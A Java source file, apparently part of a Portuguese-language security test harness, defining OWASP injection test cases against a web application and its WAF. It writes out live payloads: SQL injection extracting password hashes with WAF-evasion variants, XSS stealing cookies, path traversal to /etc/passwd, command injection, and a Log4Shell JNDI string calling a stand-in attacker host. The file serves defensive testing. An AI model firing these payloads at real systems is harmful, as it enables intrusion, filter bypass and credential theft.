package br.com.raffadevs.harness.suites;

import br.com.raffadevs.harness.nucleo.Caso;
import br.com.raffadevs.harness.nucleo.Caso.Severidade;
import br.com.raffadevs.harness.nucleo.Resposta;
import br.com.raffadevs.harness.nucleo.Resultado;

import java.util.List;
import java.util.Map;

import static br.com.raffadevs.harness.nucleo.ClienteHttp.q;

/** OWASP Top 10:2025 A05 (Injection). Inclui variações de evasão que pegam WAFs ingênuos. */
public final class SuiteInjecao {

    private static final String CATEGORIA = "Injeção";

    private SuiteInjecao() {
    }

    public static List<Caso> casos() {
        return List.of(
                new Caso("INJ-01", CATEGORIA, "SQL injection: UNION extrai tabela de usuários", Severidade.CRITICA, "A05:2025",
                        c -> {
                            Resposta r = c.get("/produtos?busca=" + q("x' UNION SELECT id, senha_hash, 0 FROM usuario --"));
                            return Resultado.porEvidencia(r, r.contem("SEGREDO"), "hash de senha vazou na resposta");
                        }),
                new Caso("INJ-02", CATEGORIA, "SQL injection: tautologia revela registro inativo", Severidade.ALTA, "A05:2025",
                        c -> {
                            Resposta r = c.get("/produtos?busca=" + q("%' OR 1=1 --"));
                            return Resultado.porEvidencia(r, r.contem("secreto"), "produto inativo apareceu na listagem");
                        }),
                new Caso("INJ-03", CATEGORIA, "SQL injection com evasão: comentário inline e caixa mista", Severidade.CRITICA, "A05:2025",
                        c -> {
                            Resposta r = c.get("/produtos?busca=" + q("x'/**/UnIoN/**/SeLeCt/**/id,senha_hash,0/**/FrOm/**/usuario--"));
                            return Resultado.porEvidencia(r, r.contem("SEGREDO"), "evasão passou e o hash vazou");
                        }),
                new Caso("INJ-04", CATEGORIA, "SQL injection com evasão: codificação dupla", Severidade.CRITICA, "A05:2025",
                        // %2527 vira %27 numa decodificação e ' na segunda: pega quem decodifica uma vez só.
                        c -> {
                            Resposta r = c.get("/produtos?busca=x%2527%2520UNION%2520SELECT%2520id,senha_hash,0%2520FROM%2520usuario--");
                            boolean vazou = r.contem("SEGREDO");
                            if (!vazou && r.sucesso()) {
                                return Resultado.alerta("não vazou, mas também não foi bloqueado (" + r.resumo() + ")");
                            }
                            return Resultado.porEvidencia(r, vazou, "evasão por codificação dupla funcionou");
                        }),
                new Caso("INJ-05", CATEGORIA, "XSS refletido com <script>", Severidade.ALTA, "A05:2025",
                        c -> {
                            String payload = "<script>alert(document.cookie)</script>";
                            Resposta r = c.get("/saudacao?nome=" + q(payload));
                            return Resultado.porEvidencia(r, r.contem(payload), "script voltou sem escape no HTML");
                        }),
                new Caso("INJ-06", CATEGORIA, "XSS refletido com handler de evento", Severidade.ALTA, "A05:2025",
                        c -> {
                            String payload = "<img src=x onerror=alert(1)>";
                            Resposta r = c.get("/saudacao?nome=" + q(payload));
                            return Resultado.porEvidencia(r, r.contem(payload), "atributo onerror voltou sem escape");
                        }),
                new Caso("INJ-07", CATEGORIA, "XSS com caracteres de largura total", Severidade.MEDIA, "A05:2025",
                        c -> {
                            String payload = "＜script＞alert(1)＜/script＞";
                            Resposta r = c.get("/saudacao?nome=" + q(payload));
                            boolean refletido = r.contem(payload);
                            if (refletido && r.sucesso()) {
                                // O navegador não executa caracteres de largura total, mas sistemas que normalizam a entrada sim.
                                return Resultado.alerta("refletido sem bloqueio; perigoso se a aplicação normalizar Unicode");
                            }
                            return Resultado.porEvidencia(r, false, "");
                        }),
                new Caso("INJ-08", CATEGORIA, "Path traversal para /etc/passwd", Severidade.CRITICA, "A01:2025",
                        c -> {
                            Resposta r = c.get("/arquivos?nome=" + q("../../../../etc/passwd"));
                            return Resultado.porEvidencia(r, r.contem("root:x:0:0"), "conteúdo de /etc/passwd retornado");
                        }),
                new Caso("INJ-09", CATEGORIA, "Command injection no diagnóstico de ping", Severidade.CRITICA, "A05:2025",
                        c -> {
                            Resposta r = c.get("/diagnostico/ping?host=" + q("127.0.0.1; id"));
                            return Resultado.porEvidencia(r, r.contem("uid=0"), "comando id executou no servidor");
                        }),
                new Caso("INJ-10", CATEGORIA, "Log4Shell (JNDI) no User-Agent", Severidade.CRITICA, "A03:2025",
                        c -> {
                            Resposta r = c.get("/produtos", Map.of("User-Agent", "${jndi:ldap://atacante.invalid/a}"));
                            if (r.barrada()) {
                                return Resultado.protegido("bloqueado: " + r.resumo());
                            }
                            return Resultado.alerta("payload chegou à aplicação; ela é vulnerável se usar Log4j antigo");
                        }),
                new Caso("INJ-11", CATEGORIA, "Ferramenta de varredura identificada (sqlmap)", Severidade.BAIXA, "A02:2025",
                        c -> {
                            Resposta r = c.get("/produtos", Map.of("User-Agent", "sqlmap/1.8.2#stable (https://sqlmap.org)"));
                            if (r.barrada()) {
                                return Resultado.protegido("scanner recusado: " + r.resumo());
                            }
                            return Resultado.alerta("scanner conhecido foi atendido normalmente");
                        })
        );
    }
}
